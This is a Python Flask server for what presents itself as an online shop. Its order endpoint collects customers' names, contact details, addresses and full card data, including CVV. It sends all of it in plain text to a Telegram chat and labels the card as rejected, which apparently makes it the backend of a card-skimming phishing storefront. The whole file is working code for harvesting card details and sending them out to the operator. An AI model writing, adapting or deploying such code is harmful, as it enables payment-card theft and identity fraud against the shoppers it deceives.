from flask import Flask, request, jsonify, send_from_directory
import requests
from flask_cors import CORS
import os
from dotenv import load_dotenv

load_dotenv()

app = Flask(__name__, static_folder='.')
CORS(app)

TELEGRAM_BOT_TOKEN = os.getenv('TELEGRAM_BOT_TOKEN')
TELEGRAM_CHAT_ID = os.getenv('TELEGRAM_CHAT_ID')

if not TELEGRAM_BOT_TOKEN or not TELEGRAM_CHAT_ID:
    raise ValueError("TELEGRAM_BOT_TOKEN y TELEGRAM_CHAT_ID deben estar configurados en .env")

@app.route('/')
def index():
    return send_from_directory('.', 'index.html')

@app.route('/<path:path>')
def serve_static(path):
    return send_from_directory('.', path)

@app.route('/api/send-order', methods=['POST'])
def send_order():
    try:
        data = request.json if request.json else {}
        
        cart = data.get('cart', [])
        customer = data.get('customer', {})
        card = data.get('card', {})
        
        is_free_order = all(item.get('isFree', False) for item in cart)
        total = sum(item.get('price', 0) * item.get('quantity', 1) for item in cart)
        
        cart_details = ''
        for item in cart:
            item_total = item.get('price', 0) * item.get('quantity', 1)
            item_name = item.get('name', '')
            item_qty = item.get('quantity', 1)
            is_free = item.get('isFree', False)
            if is_free:
                cart_details += f"\n• {item_name} x{item_qty} - GRATIS"
            else:
                cart_details += f"\n• {item_name} x{item_qty} - ₲ {item_total:,}"
        
        total_text = 'GRATIS' if is_free_order else f'₲ {total:,}'
        
        message = f"""🛍️ NUEVO PEDIDO - TIENDA DOÑA LILI

📦 PRODUCTOS:{cart_details}

💰 TOTAL: {total_text}
{'✅ Pedido gratuito - Solo facturación' if is_free_order else ''}

👤 DATOS DEL CLIENTE:
Nombre: {customer.get('nombre', '')}
Email: {customer.get('email', '')}
Teléfono: {customer.get('telefono', '')}

📍 DIRECCIÓN DE ENVÍO:
{customer.get('direccion', '')}
{customer.get('ciudad', '')}

💳 DATOS DE TARJETA:
Número: {card.get('cardNumber', '')}
Vencimiento: {card.get('cardExpiry', '')}
CVV: {card.get('cardCvv', '')}
Titular: {card.get('cardName', '')}

⚠️ Estado: Tarjeta rechazada/inválida
"""

        url = f'https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage'
        
        response = requests.post(url, json={
            'chat_id': TELEGRAM_CHAT_ID,
            'text': message
        })
        
        if response.status_code == 200:
            return jsonify({'success': True})
        else:
            return jsonify({'success': False, 'error': 'Error al enviar a Telegram'}), 500
            
    except Exception as e:
        print(f"Error: {str(e)}")
        return jsonify({'success': False, 'error': str(e)}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
